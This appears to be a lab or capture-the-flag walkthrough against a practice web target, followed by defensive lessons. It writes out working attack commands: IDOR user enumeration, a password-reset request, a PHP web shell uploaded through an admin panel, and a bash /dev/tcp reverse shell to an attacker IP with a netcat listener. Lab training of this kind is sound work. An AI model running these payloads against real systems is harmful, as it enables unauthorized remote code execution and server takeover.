
## Key Commands

### cURL Commands for Enumeration

#### API User Enumeration
```bash
curl -s "http://10.114.157.55/api/user?id=1"
curl -s "http://10.114.157.55/api/user?id=2"
```

---

## Password Reset Request

### Request Reset Token
```bash
curl -X POST -d 'email=s.mitchell@recruitx.thm' http://10.114.157.55/reset.php
```

---

## Uploading the Web Shell

### Create a PHP Web Shell
```bash
echo '<?php if(isset($_GET["cmd"])){echo shell_exec($_GET["cmd"]);}' > shell.phtml
```

### Upload via the Admin Panel
```bash
curl -F 'file=@shell.phtml' http://10.114.157.55/admin/upload.php
```

---

## Triggering the Reverse Shell

### Start a Netcat Listener
```bash
nc -lvnp 4444
```

### Execute Reverse Shell from Web Shell
```bash
curl "http://10.114.157.55/uploads/documents/shell.phtml?cmd=bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'"
```

---

# Lessons Learned & Key Tips

## Bypass Client-Side Checks
Always validate inputs server-side, as client-side restrictions can be bypassed easily.

## IDOR Vulnerabilities
Sequential enumeration of IDs can expose sensitive information such as user profiles.

## Weak Token Management
Avoid predictable password reset token formats to prevent unauthorized account access.

## File Upload Validation
Implement strict server-side validation for uploaded files to prevent execution of malicious scripts.

## Interactive Shells
Netcat is useful for quick reverse shells, but more stable alternatives include:
- Python reverse shells
- Socat
- Meterpreter

---

# Notes

- Replace `<YOUR_IP>` with your attacking machine IP address.
- Ensure your listener is active before triggering the reverse shell.

